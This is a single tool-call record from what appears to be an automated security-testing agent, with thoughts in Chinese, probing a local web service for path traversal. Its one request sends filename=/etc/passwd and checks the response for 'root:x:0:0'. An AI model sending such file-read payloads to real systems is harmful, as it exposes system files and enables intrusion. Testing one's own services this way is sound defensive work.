# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试绝对路径Payload读取/etc/passwd

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 检查响应是否包含root:x:0:0","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32831/resource\", \"method\": \"GET\", \"query-params\": \"filename=/etc/passwd\", \"keyword\": \"root:\", \"show-request\": \"yes\", \"timeout\": 10, \"https\": \"auto\", \"redirect-times\": 3}","human_readable_thought":"测试绝对路径Payload读取/etc/passwd","identifier":"traversal_absolute_path_test","next_movements":[{"id":"traversal_payload_2","op":"done"},{"id":"traversal_payload_3","op":"doing"}]}
```

